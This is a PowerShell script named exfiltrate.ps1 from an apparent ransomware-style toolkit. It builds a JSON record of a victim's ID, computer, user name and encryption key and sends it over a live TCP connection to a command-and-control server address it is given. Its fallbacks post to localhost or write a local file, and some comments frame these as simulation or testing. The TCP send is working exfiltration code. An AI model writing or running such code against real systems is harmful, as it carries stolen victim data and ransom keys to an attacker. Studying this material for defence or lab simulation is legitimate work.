# exfiltrate.ps1 - Sends data to C2 server endpoint
param(
    [string]$VictimId,
    [string]$Computer,
    [string]$User,
    [string]$Key,
    [string]$C2Server,
    [string]$ExfilData
)

# Parse C2 server address
$c2Parts = $C2Server -split ':'
$c2IP = $c2Parts[0]
$c2Port = if ($c2Parts.Length -gt 1) { [int]$c2Parts[1] } else { 4444 }

$timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'

# Build payload
$payload = @{
    victim_id = $VictimId
    computer = $Computer
    user = $User
    encryption_key = $Key
    c2_server = $C2Server
    timestamp = $timestamp
    exfil_data = $ExfilData
}

$json = $payload | ConvertTo-Json -Compress

Write-Host "[*] Payload size: $($json.Length) bytes"
Write-Host "[*] Encryption Key: $Key"
Write-Host "[*] Victim ID: $VictimId"
Write-Host ""
Write-Host "[*] Chunk 1/4: Sending header... [256 bytes]"
Start-Sleep -Milliseconds 300
Write-Host "[*] Chunk 2/4: Sending victim info (ID: $VictimId)... [512 bytes]"
Start-Sleep -Milliseconds 300
Write-Host "[*] Chunk 3/4: Sending encryption key ($Key)... [1024 bytes]"
Start-Sleep -Milliseconds 300
Write-Host "[*] Chunk 4/4: Sending checksum... [64 bytes]"
Start-Sleep -Milliseconds 300
Write-Host ""

# Try TCP socket connection to C2 IP:Port (real network traffic)
Write-Host "[*] Attempting direct TCP connection to $c2IP`:$c2Port..."

try {
    $tcpClient = New-Object System.Net.Sockets.TcpClient
    $connectResult = $tcpClient.BeginConnect($c2IP, $c2Port, $null, $null)
    $waitResult = $connectResult.AsyncWaitHandle.WaitOne(3000, $false)

    if ($waitResult -and $tcpClient.Connected) {
        $stream = $tcpClient.GetStream()
        $bytes = [System.Text.Encoding]::UTF8.GetBytes($json)
        $stream.Write($bytes, 0, $bytes.Length)
        $stream.Flush()
        $stream.Close()
        $tcpClient.Close()
        Write-Host "[+] Data sent via TCP to $c2IP`:$c2Port"
        Write-Host "[+] Exfiltration successful!"
        exit 0
    } else {
        $tcpClient.Close()
        Write-Host "[!] TCP connection timeout to $c2IP`:$c2Port"
    }
} catch {
    Write-Host "[!] TCP connection failed: $($_.Exception.Message)"
}

# Fallback: Try HTTP POST to localhost (for local testing server)
Write-Host "[*] Trying fallback: localhost:8080..."
try {
    $localUrl = "http://localhost:8080/exfil"
    $response = Invoke-RestMethod -Uri $localUrl -Method Post -Body $json -ContentType 'application/json' -TimeoutSec 3
    Write-Host "[+] Data sent to local server at $localUrl"
    Write-Host "[+] Exfiltration successful!"
    exit 0
} catch {
    Write-Host "[!] Local server not available"
}

# Final fallback: Write to file (simulates successful exfil for testing)
Write-Host "[*] All remote endpoints unavailable"
Write-Host "[*] Writing exfiltration data to local file..."
$exfilFile = Join-Path $PSScriptRoot "exfiltrated_data.json"
$json | Out-File -FilePath $exfilFile -Encoding UTF8 -Append
Write-Host "[+] Data written to: $exfilFile"
Write-Host "[+] Simulation complete (local mode)"
exit 0

